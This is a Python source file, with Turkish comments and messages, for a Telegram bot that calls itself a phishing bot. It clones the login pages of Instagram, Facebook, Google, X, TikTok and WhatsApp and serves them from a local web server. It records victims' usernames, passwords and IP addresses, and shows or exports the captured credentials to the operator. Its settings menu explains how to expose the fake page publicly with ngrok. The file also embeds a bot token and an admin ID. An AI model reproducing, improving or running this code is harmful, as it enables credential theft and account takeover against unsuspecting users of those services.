#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
SQL VEYAT Telegram Bot
=======================
Tam özellikli phishing botu — sadece butonlarla, komut yok.

Token: 9047166051:AAFroD6svMlAGWEhu8TJRcnclZu7MTdnAVE
Admin: 8474072848
"""

import os
import json
import logging
import asyncio
from datetime import datetime
from pathlib import Path
from typing import Optional
import threading
from http.server import HTTPServer, BaseHTTPRequestHandler
import urllib.parse

import requests
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import (
    Application, CommandHandler, CallbackQueryHandler,
    ContextTypes, MessageHandler, filters
)

# ═══════════════════════ AYARLAR ═══════════════════════
TOKEN = "9047166051:AAFroD6svMlAGWEhu8TJRcnclZu7MTdnAVE"
ADMIN_ID = 8474072848
LOG_DIR = Path.home() / ".config" / "sql_veyat_bot"
KAYIT_DOSYASI = LOG_DIR / "credentials.jsonl"
KLON_DIZIN = LOG_DIR / "klonlar"
PORT = 8080

logging.basicConfig(
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
    level=logging.INFO
)
logger = logging.getLogger(__name__)

# ═══════════════════════ MARKALAR ═══════════════════════
MARKALAR = {
    "instagram": {"ad": "Instagram", "emoji": "📸", "url": "https://www.instagram.com/accounts/login/"},
    "facebook": {"ad": "Facebook", "emoji": "📘", "url": "https://www.facebook.com/login"},
    "google": {"ad": "Google", "emoji": "🔍", "url": "https://accounts.google.com/signin"},
    "twitter": {"ad": "X (Twitter)", "emoji": "🐦", "url": "https://x.com/i/flow/login"},
    "tiktok": {"ad": "TikTok", "emoji": "🎵", "url": "https://www.tiktok.com/login/phone-or-email"},
    "whatsapp": {"ad": "WhatsApp", "emoji": "💬", "url": "https://web.whatsapp.com/"},
}

# ═══════════════════════ KLON SİSTEMİ ═══════════════════════
def klon_yolu(marka: str) -> Path:
    KLON_DIZIN.mkdir(parents=True, exist_ok=True)
    return KLON_DIZIN / f"{marka}.html"

def klon_kaydet(marka: str, html: str):
    try:
        klon_yolu(marka).write_text(html, encoding="utf-8")
        logger.info(f"Klon kaydedildi: {marka}")
    except Exception as e:
        logger.error(f"Klon hatası: {e}")

def klon_yukle(marka: str) -> Optional[str]:
    try:
        dosya = klon_yolu(marka)
        if dosya.exists():
            return dosya.read_text(encoding="utf-8")
    except Exception as e:
        logger.error(f"Klon yükleme hatası: {e}")
    return None

def klon_indir(url: str) -> Optional[str]:
    try:
        headers = {
            'User-Agent': 'Mozilla/5.0 (Linux; Android 4.4; Nexus 5 Build/KRT16P) AppleWebKit/537.36',
            'Accept': 'text/html,application/xhtml+xml',
        }
        r = requests.get(url, headers=headers, timeout=15)
        if r.status_code == 200:
            return r.text
    except Exception as e:
        logger.error(f"Klon indirme hatası: {e}")
    return None

# ═══════════════════════ KİMLİK KAYIT ═══════════════════════
def kimlik_kaydet(veri: dict):
    try:
        LOG_DIR.mkdir(parents=True, exist_ok=True)
        with open(KAYIT_DOSYASI, "a", encoding="utf-8") as f:
            f.write(json.dumps(veri, ensure_ascii=False) + "\n")
        logger.info(f"Kimlik kaydedildi: {veri.get('kullanici', '?')}")
    except Exception as e:
        logger.error(f"Kimlik kayıt hatası: {e}")

def kimlikler_oku(limit: int = 50) -> list:
    try:
        if not KAYIT_DOSYASI.exists():
            return []
        with open(KAYIT_DOSYASI, encoding="utf-8") as f:
            lines = f.readlines()[-limit:]
            return [json.loads(line) for line in lines]
    except Exception as e:
        logger.error(f"Kimlik okuma hatası: {e}")
        return []

# ═══════════════════════ HTTP SERVER ═══════════════════════
class PhishingHandler(BaseHTTPRequestHandler):
    """Phishing HTTP handler."""
    
    marka = "instagram"
    klon_html = ""
    
    def do_GET(self):
        """GET isteği — klon sayfasını göster."""
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.end_headers()
        self.wfile.write(self.klon_html.encode("utf-8"))
    
    def do_POST(self):
        """POST isteği — form verilerini yakala."""
        content_length = int(self.headers.get('Content-Length', 0))
        post_data = self.rfile.read(content_length).decode("utf-8")
        
        # Form verilerini parse et
        params = urllib.parse.parse_qs(post_data)
        
        veri = {
            "zaman": datetime.now().isoformat(),
            "ip": self.client_address[0],
            "marka": self.marka,
            "kullanici": params.get("kullanici", params.get("email", ["?"]))[0],
            "sifre": params.get("sifre", params.get("pass", ["?"]))[0],
        }
        
        kimlik_kaydet(veri)
        
        # Başarı sayfası
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.end_headers()
        basari_html = f"""
        <!DOCTYPE html>
        <html>
        <head><title>Başarılı!</title></head>
        <body style="font-family:sans-serif;text-align:center;padding:50px;">
            <h1>✅ Giriş Başarılı!</h1>
            <p>Hoş geldin, {veri['kullanici']}!</p>
            <p>Bilgilerin kaydedildi.</p>
        </body>
        </html>
        """
        self.wfile.write(basari_html.encode("utf-8"))
    
    def log_message(self, format, *args):
        """Logları sustur."""
        pass

def server_baslat(marka: str, klon: str):
    """HTTP server'ı başlat."""
    PhishingHandler.marka = marka
    PhishingHandler.klon_html = klon
    
    server = HTTPServer(("0.0.0.0", PORT), PhishingHandler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    logger.info(f"Server başlatıldı: port {PORT}, marka {marka}")
    return server

# ═══════════════════════ BOT KOMUTLARI ═══════════════════════
async def baslat(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """/start komutu — ana menü."""
    keyboard = [
        [InlineKeyboardButton("🎣 Phishing Başlat", callback_data="phishing_menu")],
        [InlineKeyboardButton("📊 Yakalanan Kimlikler", callback_data="kimlikler")],
        [InlineKeyboardButton("⚙️ Ayarlar", callback_data="settings")],
    ]
    if update.effective_user.id == ADMIN_ID:
        keyboard.append([InlineKeyboardButton("👑 Admin Panel", callback_data="admin")])
    
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    await update.message.reply_text(
        "🎣 **SQL VEYAT Phishing Bot**\n\n"
        "Hoş geldin! Phishing saldırılarını yönet.\n\n"
        "📌 **Özellikler:**\n"
        "• 6 farklı site desteği\n"
        "• Gerçek klon indirme\n"
        "• Kimlik yakalama\n"
        "• Admin paneli\n\n"
        "👇 Aşağıdan başla:",
        reply_markup=reply_markup,
        parse_mode="Markdown"
    )


async def phishing_menu(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Phishing menüsü."""
    query = update.callback_query
    await query.answer()
    
    keyboard = []
    for key, marka in MARKALAR.items():
        keyboard.append([
            InlineKeyboardButton(
                f"{marka['emoji']} {marka['ad']}",
                callback_data=f"phishing_{key}"
            )
        ])
    keyboard.append([InlineKeyboardButton("🔙 Geri", callback_data="back_main")])
    
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    await query.edit_message_text(
        "🎣 **Phishing — Site Seç**\n\n"
        "Hangi sitenin phishing sayfasını oluşturmak istiyorsun?",
        reply_markup=reply_markup,
        parse_mode="Markdown"
    )


async def phishing_baslat(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Seçilen marka için phishing başlat."""
    query = update.callback_query
    await query.answer()
    
    data = query.data
    marka_key = data.replace("phishing_", "")
    
    if marka_key not in MARKALAR:
        await query.edit_message_text("❌ Geçersiz site!")
        return
    
    marka = MARKALAR[marka_key]
    
    # Klonu kontrol et
    klon = klon_yukle(marka_key)
    if not klon:
        await query.edit_message_text(
            f"⏳ **{marka['ad']} klonu indiriliyor...**\n\n"
            f"⏱️ Bu işlem biraz sürebilir.",
            parse_mode="Markdown"
        )
        klon = klon_indir(marka['url'])
        if klon:
            klon_kaydet(marka_key, klon)
    
    if not klon:
        await query.edit_message_text(
            f"❌ **{marka['ad']} klonu indirilemedi!**\n\n"
            f"İnternet bağlantını kontrol et.",
            parse_mode="Markdown"
        )
        return
    
    # Form ekle (eğer yoksa)
    if '<form' not in klon.lower():
        form_html = '''
        <form method="POST" action="/giris" style="max-width:350px;margin:100px auto;padding:20px;font-family:sans-serif;">
            <input type="text" name="kullanici" placeholder="Kullanıcı adı" required style="width:100%;padding:10px;margin-bottom:10px;">
            <input type="password" name="sifre" placeholder="Şifre" required style="width:100%;padding:10px;margin-bottom:10px;">
            <button type="submit" style="width:100%;padding:10px;background:#0095f6;color:white;border:none;border-radius:5px;cursor:pointer;">Giriş Yap</button>
        </form>
        '''
        if '</body>' in klon:
            klon = klon.replace('</body>', form_html + '</body>')
    
    # Server başlat
    try:
        server_baslat(marka_key, klon)
    except OSError:
        pass  # Port zaten kullanımda
    
    keyboard = [
        [InlineKeyboardButton("📊 Kimlikleri Gör", callback_data="kimlikler")],
        [InlineKeyboardButton("🔙 Ana Menü", callback_data="back_main")],
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    await query.edit_message_text(
        f"🚀 **{marka['ad']} Phishing Başlatıldı!**\n\n"
        f"📱 **Site:** {marka['ad']}\n"
        f"🔗 **Port:** {PORT}\n"
        f"⏰ **Başlangıç:** {datetime.now().strftime('%H:%M:%S')}\n\n"
        f"⚠️ **Not:** Gerçek phishing için ngrok kullan:\n"
        f"```\nngrok http {PORT}\n```\n\n"
        f"💡 **Yakalanan Kimlikler:** Aşağıdaki butona tıkla!",
        reply_markup=reply_markup,
        parse_mode="Markdown"
    )


async def kimlikler_goster(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Yakalanan kimlikleri göster."""
    query = update.callback_query
    await query.answer()
    
    kimlikler = kimlikler_oku(limit=10)
    
    if not kimlikler:
        await query.edit_message_text(
            "📊 **Yakalanan Kimlikler**\n\n"
            "❌ Henüz kimlik yakalanmadı.\n\n"
            "Phishing başlat ve birini bekle!",
            parse_mode="Markdown"
        )
        return
    
    metin = "📊 **Son Yakalanan Kimlikler**\n\n"
    for i, k in enumerate(kimlikler, 1):
        metin += f"**{i}.** 👤 `{k.get('kullanici', '?')}`\n"
        metin += f"    🔑 `{k.get('sifre', '?')}`\n"
        metin += f"    🌐 {k.get('marka', '?')}\n"
        metin += f"    🕐 {k.get('zaman', '?')[:19]}\n\n"
    
    keyboard = [
        [InlineKeyboardButton("🗑️ Tümünü Sil", callback_data="kimlikler_sil")],
        [InlineKeyboardButton("🔙 Geri", callback_data="back_main")],
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    await query.edit_message_text(
        metin,
        reply_markup=reply_markup,
        parse_mode="Markdown"
    )


async def kimlikler_sil(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Tüm kimlikleri sil."""
    query = update.callback_query
    await query.answer()
    
    if KAYIT_DOSYASI.exists():
        KAYIT_DOSYASI.unlink()
    
    await query.edit_message_text(
        "🗑️ **Tüm kimlikler silindi!**\n\n"
        "Yeni phishing saldırısı başlatabilirsin.",
        parse_mode="Markdown"
    )


async def admin_panel(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Admin paneli."""
    query = update.callback_query
    await query.answer()
    
    if update.effective_user.id != ADMIN_ID:
        await query.edit_message_text("❌ Bu sayfa sadece admin için!")
        return
    
    kimlikler = kimlikler_oku(limit=100)
    klonlar = list(KLON_DIZIN.glob("*.html")) if KLON_DIZIN.exists() else []
    
    keyboard = [
        [InlineKeyboardButton("🗑️ Tüm Kimlikleri Sil", callback_data="admin_clear_kimlikler")],
        [InlineKeyboardButton("🗑️ Tüm Klonları Sil", callback_data="admin_clear_klonlar")],
        [InlineKeyboardButton("📥 Dışa Aktar", callback_data="admin_export")],
        [InlineKeyboardButton("🔙 Geri", callback_data="back_main")],
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    await query.edit_message_text(
        f"👑 **Admin Panel**\n\n"
        f"📊 **Toplam Kimlik:** {len(kimlikler)}\n"
        f"📁 **Kayıtlı Klon:** {len(klonlar)}\n"
        f"💾 **Kayıt Dosyası:** `{KAYIT_DOSYASI}`\n"
        f"📂 **Klon Dizini:** `{KLON_DIZIN}`\n\n"
        f"🤖 **Bot:** SQL VEYAT Phishing Bot\n"
        f"👑 **Admin:** <code>{ADMIN_ID}</code>",
        reply_markup=reply_markup,
        parse_mode="Markdown"
    )


async def admin_clear_kimlikler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Admin — tüm kimlikleri sil."""
    query = update.callback_query
    await query.answer()
    
    if KAYIT_DOSYASI.exists():
        KAYIT_DOSYASI.unlink()
    
    await query.edit_message_text("🗑️ Tüm kimlikler silindi!")


async def admin_clear_klonlar(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Admin — tüm klonları sil."""
    query = update.callback_query
    await query.answer()
    
    if KLON_DIZIN.exists():
        for f in KLON_DIZIN.glob("*.html"):
            f.unlink()
    
    await query.edit_message_text("🗑️ Tüm klonlar silindi!")


async def admin_export(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Admin — kimlikleri dışa aktar."""
    query = update.callback_query
    await query.answer()
    
    kimlikler = kimlikler_oku(limit=1000)
    
    if not kimlikler:
        await query.edit_message_text("❌ Dışa aktarılacak kimlik yok!")
        return
    
    # JSON olarak hazırla
    export_data = json.dumps(kimlikler, ensure_ascii=False, indent=2)
    
    # Dosyaya kaydet
    export_file = LOG_DIR / f"export_{datetime.now().strftime('%Y%m%d_%H%M%S')}.json"
    export_file.write_text(export_data, encoding="utf-8")
    
    await query.edit_message_text(
        f"📥 **Dışa Aktarma Tamamlandı!**\n\n"
        f"📄 **Dosya:** `{export_file.name}`\n"
        f"📊 **Kimlik Sayısı:** {len(kimlikler)}\n"
        f"💾 **Konum:** `{export_file}`",
        parse_mode="Markdown"
    )


async def settings(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Ayarlar."""
    query = update.callback_query
    await query.answer()
    
    keyboard = [
        [InlineKeyboardButton("🔙 Geri", callback_data="back_main")],
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    await query.edit_message_text(
        "⚙️ **Ayarlar**\n\n"
        "🤖 **Bot:** SQL VEYAT Phishing Bot\n"
        "👑 **Admin:** <code>{}</code>\n"
        "💾 **Kayıt:** `{}`\n"
        "📁 **Klonlar:** `{}`\n"
        "🔌 **Port:** `{}`\n\n"
        "🔧 **Gerçek Phishing İçin:**\n"
        "1. ngrok yükle: `npm install -g ngrok`\n"
        "2. Tunnel aç: `ngrok http 8080`\n"
        "3. Linki kurgula",
        reply_markup=reply_markup,
        parse_mode="Markdown"
    )


async def back_main(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Ana menüye dön."""
    query = update.callback_query
    await query.answer()
    
    keyboard = [
        [InlineKeyboardButton("🎣 Phishing Başlat", callback_data="phishing_menu")],
        [InlineKeyboardButton("📊 Yakalanan Kimlikler", callback_data="kimlikler")],
        [InlineKeyboardButton("⚙️ Ayarlar", callback_data="settings")],
    ]
    if update.effective_user.id == ADMIN_ID:
        keyboard.append([InlineKeyboardButton("👑 Admin Panel", callback_data="admin")])
    
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    await query.edit_message_text(
        "🎣 **SQL VEYAT Phishing Bot**\n\n"
        "Ana menü:",
        reply_markup=reply_markup,
        parse_mode="Markdown"
    )


# ═══════════════════════ ANA ═══════════════════════
def main():
    """Botu başlat."""
    print("🎣 SQL VEYAT Phishing Bot başlatılıyor...")
    print(f"📁 Log dizini: {LOG_DIR}")
    print(f"👑 Admin ID: {ADMIN_ID}")
    print(f"🔌 Port: {PORT}")
    
    application = Application.builder().token(TOKEN).build()
    
    # Komutlar
    application.add_handler(CommandHandler("start", baslat))
    
    # Callback'ler
    application.add_handler(CallbackQueryHandler(phishing_menu, pattern="^phishing_menu$"))
    application.add_handler(CallbackQueryHandler(phishing_baslat, pattern="^phishing_"))
    application.add_handler(CallbackQueryHandler(kimlikler_goster, pattern="^kimlikler$"))
    application.add_handler(CallbackQueryHandler(kimlikler_sil, pattern="^kimlikler_sil$"))
    application.add_handler(CallbackQueryHandler(admin_panel, pattern="^admin$"))
    application.add_handler(CallbackQueryHandler(admin_clear_kimlikler, pattern="^admin_clear_kimlikler$"))
    application.add_handler(CallbackQueryHandler(admin_clear_klonlar, pattern="^admin_clear_klonlar$"))
    application.add_handler(CallbackQueryHandler(admin_export, pattern="^admin_export$"))
    application.add_handler(CallbackQueryHandler(settings, pattern="^settings$"))
    application.add_handler(CallbackQueryHandler(back_main, pattern="^back_main$"))
    
    print("✅ Bot hazır! Ctrl+C ile durdur.")
    application.run_polling(allowed_updates=Update.ALL_TYPES)


if __name__ == "__main__":
    main()